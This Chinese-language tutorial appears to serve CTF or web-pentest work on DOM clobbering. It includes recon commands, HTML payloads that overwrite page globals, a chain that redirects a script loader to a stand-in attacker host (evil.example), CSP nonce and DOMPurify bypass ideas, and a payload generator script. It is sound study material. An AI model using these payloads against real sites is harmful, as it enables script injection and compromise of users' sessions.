---
title: DOM Clobbering 命名元素覆盖与利用链
categories: ["web"]
topics: ["DOM Clobbering", "命名元素覆盖", "CSP nonce 劫持", "sanitizer 绕过"]
signals: ["dom clobbering", "window 全局被覆盖", "name 属性注入", "nonce 读取点", "DOMPurify 放行"]
load_when: 注入点只能插 HTML 不能执行脚本，而页面 JS 依赖全局变量、表单命名访问或动态脚本加载时加载
---

# DOM Clobbering 命名元素覆盖与利用链

> **适用版本**：Chrome / Firefox / Safari 近两年稳定版；`id` 与 `name` 的覆盖优先级、`form.elements` 命名索引、SVG 命名空间下的表现各引擎有差异，凡涉及判定的地方标「需实测」
> **最后更新**：2026-12-05
> **覆盖**：命名表单与图像覆盖全局变量、name/id 冲突、与 CSP nonce、sanitizer、动态脚本加载结合的利用链
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：注入点可以插 HTML（或能闭合属性），但 `<script>`、`on*` 事件处理器被白名单删掉，或者 CSP 把 inline 脚本全拦了；同时页面自身脚本里有裸全局读取（`window.cfg`、`document.forms.x`、`cfg.cdn`、`currentScript.nonce`）。这时候不要一味找 XSS bypass，先判断能不能 clobber 出一个「对象」喂给既有逻辑。

**5 分钟命令清单**

```bash
export T='https://target.example/search?q='
# 1) 抓页面与外部脚本清单
curl -s "$T" -o /tmp/page.html
grep -oE 'src="[^"]+\.js[^"]*"' /tmp/page.html | sed 's/src="//;s/"$//' > /tmp/js.list
# 2) 全局读取点、命名访问、动态脚本、nonce
grep -nE '(window|document|self)\.[A-Za-z_$][A-Za-z0-9_$]*' /tmp/page.html | head -40
grep -nE 'nonce|currentScript|createElement\(.script|\.src[[:space:]]*=' /tmp/page.html | head -40
# 3) 注入上下文：能否闭合属性、能否落成文本节点
curl -s "$T%22%3E%3Ca%20id%3Dprobe%3E1%3C%2Fa%3E" | grep -n 'id="\?probe'
# 4) 浏览器控制台断言（真正判定在这里）
#    typeof probe            -> "object"
#    probe.constructor.name  -> "HTMLAnchorElement"
# 5) sanitizer 放行面
curl -s -X POST "$T" --data-urlencode 'x=<form id=f><input name=u value=//e></form>' | grep -n '<form'
```

| 现象 | 推断 |
| --- | --- |
| 注入 `<a id=probe>` 后 `typeof probe === "object"` | 命名访问生效，clobbering 路线可走 |
| `window.probe` 是 `HTMLCollection`（length > 0） | 同名元素已存在，或 payload 被插入了多次 |
| `document.getElementById("probe")` 有值但 `window.probe` 是 `undefined` | 读取发生在模块作用域，或有 `const/let` 遮蔽，需换读取点 |
| `<form>`/`<input>` 保留但 `<script>` 被删 | 典型「允许 HTML、禁脚本」白名单，最佳战场 |
| `<script nonce="...">` + CSP 含 `strict-dynamic` | nonce / currentScript 读取点值得逆向，clobber 成功可自举执行 |
| 元素的 `name` 被删、`id` 保留 | sanitizer 做了类 `SANITIZE_DOM` 处理，只能走 `id` 路线 |

## 核心知识点

### 1. 命名访问：`id` 与 `name` 如何变成全局

HTML 规范规定：带 `id` 的元素，以及 `embed`/`form`/`iframe`/`img`/`object` 带 `name` 的元素，都以名字出现在 `window` 上（named access on the window object）。这也是「DOM Clobbering」的全部根基。

```html
<a id="cfg"></a>
<img name="cfg2">
<script>
  typeof window.cfg   // "object" -> HTMLAnchorElement
  typeof window.cfg2  // "object" -> HTMLImageElement
</script>
```

经验规则（均需实测）：`id` 命名优先于 `name`；同名多个元素得到 `HTMLCollection`；已被 `var` / `function` 声明占用的全局通常不会被覆盖，而引擎差异恰恰藏在这里。

### 2. 二级属性链：`form` + `input` 的命名索引

元素自带属性太少，真正好用的是 `form.elements` 的按名索引，它能凭空造出 `x.y` 这样的对象点：

```html
<form id="cfg">
  <input name="cdn" value="https://evil.example">
</form>
<script>
  cfg.cdn        // <input> 元素本身
  cfg.cdn.value  // "https://evil.example"
</script>
```

要点：`form.elements` 同时支持 `name` 与 `id` 索引；`<input name=a name=b>` 不合法（后一个被忽略），要并列键就写多个 `<input>`；想造三级就再嵌一层 `<fieldset>` 或用集合索引。

### 3. 用元素自带属性当字符串：`href` / `src`

`<a href>`、`<img src>`、`<input value>` 都是现成的字符串载荷位，`window.base.href` 直接等于注入的 URL：

```html
<a id="base" href="https://evil.example/"></a>
<script>location.href = window.base.href + "/next";</script>
```

反例：`HTMLCollection` 的 `toString()` 恒为 `"[object HTMLCollection]"`，因此拿集合当 URL 只会得到一个字面量垃圾值——要字符串就用单元素 + `href`/`value`。

### 4. 覆盖 `currentScript` / nonce 读取点（配合 CSP）

CSP 一旦开了 `strict-dynamic` + nonce，页面里通常有这样一段加载器：

```js
var n = document.currentScript.nonce;      // 或 document.querySelector("script[nonce]").nonce
loadScript("/widget.js", n);
```

- `document.currentScript` 是只读 getter，不能直接改写；但如果业务代码写的是裸 `currentScript.nonce`（非严格模式）或 `window.currentScript`，注入 `<a id="currentScript" nonce="ATTACKER">` 就有命中机会（需实测）。
- `document.querySelector` 不可覆盖，但它返回的是「第一个匹配元素」——若注入点顺序更靠前，让选择器命中一个非 script 的带 nonce 元素也是一种思路（需实测站点选择器）。
- 真正稳的用法不是抢 nonce，而是抢**加载器参数**：`s.src = cfg.cdn + p` 被 clobber 后，脚本从攻击者域加载，等于拿到同源执行。

### 5. sanitizer 边界：DOMPurify 与 `SANITIZE_DOM`

- DOMPurify 默认 `SANITIZE_DOM: true`，会删掉那些会覆盖既有全局的 `id`/`name`（例如 `name=location`、`id=document`、`id=forms`）。
- 但普通业务名（`cfg`、`base`、`apiUrl`、`nonce`）通常原样保留，因此「HTML 可注入 + sanitizer」的组合依然危险。
- `ALLOWED_ATTR` 里去掉 `name` 只挡一半，`id` 照样能覆盖任意非内置全局。
- 自检：

```js
DOMPurify.sanitize('<img name=location>')  // 期望为空/被移除
DOMPurify.sanitize('<a id=cfg>')           // 通常保留
```

### 6. 动态脚本加载链：把污染接到执行面

```js
const s = document.createElement("script");
s.src = window.cfg.cdn + "/widget.js";
document.head.appendChild(s);
```

若只 clobber 出 `<a id=cfg href=//evil>`，`cfg.cdn` 是 `undefined`，拼出来是 `"undefined/widget.js"`（多半 404）。要让它可用，必须 clobber 到**存在且可控的层级**：

```html
<form id="cfg"><input name="cdn" value="//evil.example"></form>
```

同类思路还有：clobber 出 `cfg.api` 改变 fetch 目标、`cfg.title` 改变 innerHTML 内容、`cfg.id` 改变后续选择器的命中对象。

### 7. `iframe name` 与窗口目标

`<iframe name="target">` 会让 `window.open(url, "target")`、`<a target="target">` 指向攻击者控制的框架。这在「表单提交结果被劫持」或「OAuth 回调写入指定窗口」的场景里很实用，也是常被忽略的命名覆盖面。

## 攻击链与解题流程

### Step 1 确认注入上下文与可用标签

**目的**：确定 payload 能落在文本节点还是属性值里，以及哪些标签能活下来。
**命令**：

```bash
curl -s "$T%22%3E%3Ca%20id%3Dprobe%3E1%3C%2Fa%3E" | grep -o 'id="\?probe"\?'
```

**前提**：存在反射或存储型 HTML 注入点。
**失败分支**：回显被实体化成 `&lt;a` → 改成闭合属性 `"><a id=probe>`；仍失败 → 检查是否落在 `<textarea>`/`<title>`/HTML 注释里，需要先闭合容器标签。

### Step 2 静态枚举可 clobber 的读取点

**目的**：把「能覆盖」变成「覆盖后有用」，找出所有 `X.Y` 形式的访问。
**命令**：

```bash
for u in $(cat /tmp/js.list); do
  echo "== $u"; curl -s "$u" | grep -oE '[a-zA-Z_$][a-zA-Z0-9_$]*\.[a-zA-Z_$][a-zA-Z0-9_$]*'
done | sort | uniq -c | sort -rn | head -60
```

**前提**：能取到打包 JS（有时需要带 Cookie 走登录态）。
**失败分支**：代码混淆 → `npx js-beautify` 后再 grep；代码分包 → 从 `import(` 或 webpack chunk 名推导其余文件。

### Step 3 构造最小 clobber 并断言类型

**目的**：先证明 `window.X` 已经是攻击者可控对象，再谈利用。
**命令**（浏览器控制台）：

```js
typeof window.cfg        // "object"
window.cfg.cdn           // <input>
window.cfg.cdn.value     // "//evil.example"
```

**前提**：Step 1 的注入点可以重复使用。
**失败分支**：得到 `undefined` → 可能是 `const` 遮蔽或 IIFE 内部变量，换下一个读取点，或改 clobber 其引用的上层对象。

### Step 4 把 clobber 接到执行面

**目的**：从「数据被污染」升级为「代码执行 / 请求劫持」。
**命令**（以加载器为目标的最小验证）：

```bash
# 架一个记录请求的接收端，确认受害者页面真的去拉了 widget.js
python3 -m http.server 8000
```

可选链路：加载器改源（`s.src = cfg.cdn + p`）；fetch 目标改域（`cfg.api`，受 `connect-src` 约束）；innerHTML 二次写入（若 sanitizer 只在入口做一次，可能触发 mXSS）。
**前提**：CSP 允许目标源，或能借同源 JSONP / 上传点跳板。
**失败分支**：CSP 收紧到 `script-src 'self'` → 退化成纯数据劫持（改表单 action、改链接）或 UI 欺骗。

### Step 5 端到端验证并收敛

**目的**：在干净会话里复现，排除 devtools 手工步骤带来的假阳性。
**命令**：

```bash
curl -s -c /tmp/c1 -b /tmp/c1 "$T" > /dev/null   # 写入/投毒
curl -s "$T" | grep -o 'id="\?probe'             # 新会话里仍存在
```

**前提**：存储型注入点，或受害者会带着攻击者构造的 URL 访问。
**失败分支**：二次转义导致 payload 失效 → 逐层记录编码（URL → HTML → JS），在第 N 层之前编码，第 N 层之后不要再编码。

## 常见变体与绕过

- SVG / MathML 命名空间：`<svg><a id="cfg" href="//e"></svg>`，部分 sanitizer 对 SVG 属性白名单更松。
- 大小写与实体编码：`ID`、`&#105;d`；HTML 解析侧不敏感，但 JS 变量名敏感，需实测。
- 非法嵌套 `<form id=a><form id=b>`：浏览器会重排成一堆 form，反而制造出集合，可绕过 `if (cfg && cfg.length)` 守卫。
- 双写 id/name：`<a id=x name=x>` 在某些读取路径下返回集合而非单元素，用来制造类型混淆。
- `iframe name` + `window.open(url, name)` 劫持窗口目标。
- 与 prototype pollution 组合：先污染 `Object.prototype`，再让被 clobber 的对象形状走通后续分支。
- 属性内注入导致标签被吞：`<a id=x title="` 这种断裂写法，有时能借属性值里的 `<` 制造真实标签（需实测）。
- 集合索引读取：`cfg[0]`、`cfg.item(0)`、`cfg.namedItem("x")` 三种写法覆盖不同业务代码路径。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 备注 |
| --- | --- | --- |
| curl 8.x | 注入与回显探测 | 用 `--data-urlencode` 避免手写编码 |
| js-beautify | 反混淆打包产物 | `npx js-beautify -f a.js` |
| Chrome / Firefox DevTools | 断言 `typeof window.X` | 关缓存、禁用扩展，避免干扰 |
| DOMPurify（Node 版） | 复现 sanitizer 放行面 | 版本必须与前端一致 |
| domclob.xyz | payload 生成参考 | 生成结果需逐条复核 |

### payload 生成脚本

```python
# domclob.py: 生成二级/三级 clobber payload 并给出 URL 编码版本
import sys
from urllib.parse import quote

TWO_LEVEL = '<form id="{root}"><input name="{leaf}" value="{val}"></form>'
ONE_LEVEL = '<a id="{name}" href="{href}"></a>'

def two_level(root, leaf, val):
    return TWO_LEVEL.format(root=root, leaf=leaf, val=val)

def one_level(name, href):
    return ONE_LEVEL.format(name=name, href=href)

if __name__ == "__main__":
    mode = sys.argv[1]
    if mode == "two":
        html = two_level(*sys.argv[2:5])
    elif mode == "one":
        html = one_level(*sys.argv[2:4])
    else:
        raise SystemExit("usage: domclob.py one|two ...")
    print(html)
    print(quote(html, safe=""))   # 作为查询参数投递时用这一行
```

### 候选全局名批探

```bash
# 只验证回显是否保留元素；真正的覆盖判定必须在浏览器里做
for n in cfg config app state apiBase apiUrl nonce base url; do
  printf '%-10s ' "$n"
  curl -s -G "$T" --data-urlencode "q=<a id=$n></a>" | grep -c "id=\"\?$n"
done
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 以为能覆盖 `document` / `location` | 注入后页面毫无变化 | 控制台看 `document.nodeType === 9`，内置全局基本不可覆盖 |
| 拿集合当字符串用 | 请求 URL 变成 `[object HTMLCollection]/x` | `String(window.cfg)` 打印确认 |
| 忽略 `const/let` 遮蔽 | `window.x` 有值但逻辑根本不读它 | 断点看作用域链，确认读取的是哪个绑定 |
| 本地 sanitizer 与线上版本不一致 | 本地能过、线上 payload 被删 | 用同版本 DOMPurify 在 Node 里跑同一段 HTML |
| 忘记 CSP | clobber 成功但资源加载被拦 | Console 里找 `Refused to load` 与违规指令名 |
| 注入点被复用两次 | payload 变成两个同名元素，`typeof` 仍是 object 但 `.href` 为 undefined | 数回显中 `id=probe` 的出现次数 |
| 混淆「命名访问」与「选择器」 | 以为 `getElementById` 可被覆盖 | 函数属性不可写，只能覆盖数据形状 |

## 进阶方向

- `strict-dynamic` 自举链：clobber 加载器 → 拉同源脚本 → 借 `document.currentScript.nonce` 传递信任。
- 与 mXSS 组合：clobber 到 `innerHTML` 写入点，用序列化/重解析差异构造真实标签。
- Trusted Types 环境：`innerHTML` 被强制为 `TrustedHTML` 后，链条迁移到 `src`/`href`/`setAttribute` 等 Sink。
- 引擎差异矩阵：`id` vs `name` 冲突、`form.elements` 索引、SVG 命名空间、集合 `toString` 逐条自测并记录成表。
- 工程化：把「读取点枚举 → 候选全局 → payload 生成 → 浏览器断言」串成可重复跑的流水线，纳入回归检查。

## 参考来源

1. PortSwigger — DOM clobbering — https://portswigger.net/web-security/dom-based/dom-clobbering（访问于 2026-12-05）
2. HTML Standard — Named access on the Window object — https://html.spec.whatwg.org/multipage/nav-history-apis.html#named-access-on-the-window-object（访问于 2026-12-05）
3. DOMPurify 源码与选项说明 — https://github.com/cure53/DOMPurify（访问于 2026-12-05）
4. MDN — HTMLCollection — https://developer.mozilla.org/en-US/docs/Web/API/HTMLCollection（访问于 2026-12-05）
5. MDN — Window — https://developer.mozilla.org/en-US/docs/Web/API/Window（访问于 2026-12-05）
6. W3C — Content Security Policy Level 3 — https://www.w3.org/TR/CSP3/（访问于 2026-12-05）
7. domclob.xyz — DOM Clobbering payload 生成器 — https://domclob.xyz/（访问于 2026-12-05）
8. PayloadsAllTheThings — https://github.com/swisskyrepo/PayloadsAllTheThings（访问于 2026-12-05）
